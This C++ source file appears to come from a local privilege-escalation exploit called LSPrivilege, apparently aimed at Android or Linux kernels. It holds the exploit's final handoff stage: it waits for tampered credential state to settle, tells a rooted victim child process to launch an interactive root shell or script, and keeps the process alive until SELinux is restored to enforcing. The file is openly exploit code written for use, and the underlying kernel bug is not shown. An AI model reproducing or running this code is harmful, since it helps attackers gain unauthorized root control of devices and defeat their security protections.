/*
 * LSPrivilege — root_child frontend procedure (Batch 4, D1=B).
 *
 * The handoff step moved out of ExploitProcedure; the body is unchanged except
 * for using the ExploitSession parameter instead of the procedure's member.
 */

#include "session/root_child_frontend.hpp"

#include "attack/ops.hpp"
#include "route/route_api.hpp"
#include "session/exploit_session.hpp"
#include "session/session_markers.h"

#include <sys/wait.h>
#include <unistd.h>

#include <fstream>
#include <iterator>
#include <string>

#include <cerrno>
#include <cstdint>
#include <cstdio>

namespace lsprivilege::session::frontend {
    StageResult RootChildPolicy::run(ExploitSession &session, const VictimChain &chain) {
        return run_root_child_handoff(session, chain);
    }

    /* Stage: settle and root-shell/script handoff. */
    StageResult run_root_child_handoff(ExploitSession &session, const VictimChain &chain) {
        const int32_t child_alive = chain.child_alive;
        const int32_t ever_rooted = chain.ever_rooted;
        /* SESSION-02: the victim protocol pipes and parked handoff state are owned
         * by the session; the child pid is owned by the victim context. */
        victim::VictimContext &pipes = session.victim;
        const pid_t child = pipes.child();
        pid_t &parked_child = session.parked_victim;
        support::UniqueFd &parked_cmd_w = session.parked_victim_cmd;

        /* Let the repaired credential and reclaimed waiter state settle before
         * dispatching the root handoff. */
        usleep(session::g_exploit_session.profile.handoff_pre_dispatch_settle_ms() * 1000U);
        attack::timer_mark("exploit complete");
        if (!ever_rooted) {
            pr_error("w2 never rooted a child\n");
            return StageResult::Failed;
        }
        if (child_alive) {
            errno = 0;
            const ssize_t sent = write(pipes.cmd_write.get(), "G", 1);
            pr_info("handoff: child=%d alive=%d sent=%zd errno=%d\n", child,
                    child_alive, sent, errno);
            if (sent != 1)
                pr_warning("failed to start root shell (child exited early)\n");
            pipes.cmd_write.reset();
            if (config::runtime_config_snapshot().script_mode) {
                /* The victim child waits for the script worker and exits when
                 * the script finishes; reap it here before the parent exits. */
                int32_t child_status = 0;
                while (waitpid(child, &child_status, 0) < 0 && errno == EINTR) {
                }
                pipes.mark_child_exited();
            }
            parked_cmd_w.reset();
        } else if (parked_child > 0) {
            if (write(parked_cmd_w.get(), "G", 1) != 1)
                pr_warning("failed to start root shell (parked child exited)\n");
            parked_cmd_w.reset();
            waitpid(parked_child, nullptr, WNOHANG);
        } else {
            pr_warning("skipping handoff: child died during W3\n");
        }
        pipes.uid_read.reset();

        if (!config::runtime_config_snapshot().script_mode) {
            /* Keep the native parent alive while the root shell is active:
             * the holder thread's kernel stack carries the fops table until
             * process teardown. The shell script's EXIT trap writes the same
             * per-run tag plus the session-done/enforcing markers. */
            char tag[64];
            snprintf(tag, sizeof(tag), "interactive-root-shell-%d", static_cast<int>(getpid()));
            pr_success("interactive root shell active; exit or disconnect to finish\n");
            /* The rooted victim child waits for the root-shell worker and
             * exits when the shell exits. Waiting on it tracks the real shell
             * lifetime, so a manual `setenforce 1` inside the shell does not
             * make the parent tear down early. */
            if (child > 0) {
                int32_t child_status = 0;
                while (waitpid(child, &child_status, 0) < 0 && errno == EINTR) {
                }
                pipes.mark_child_exited();
            }
            if (config::runtime_config_snapshot().file_logging) {
                const std::string &log_path = config::runtime_config_snapshot().ksu_log_path;
                for (;;) {
                    std::ifstream log(log_path, std::ios::binary);
                    if (log) {
                        const std::string text((std::istreambuf_iterator<char>(log)),
                                               std::istreambuf_iterator<char>());
                        if (text.find(tag) != std::string::npos &&
                            text.find(session::kSessionDoneMarker) != std::string::npos &&
                            text.find(session::kSessionEnforceMarker) != std::string::npos) {
                            break;
                        }
                    }
                    usleep(100000);
                }
            } else {
                /* The shell worker's EXIT trap restores Enforcing before the
                 * worker exits, so this should already be satisfied now that
                 * waitpid() has returned. */
                for (;;) {
                    if (attack::check_selinux_off() == 0) break;
                    usleep(100000);
                }
            }
            pr_success("interactive root shell exited; SELinux restored\n");
            return StageResult::Done;
        }

        return StageResult::Done;
    }
} // namespace lsprivilege::session::frontend
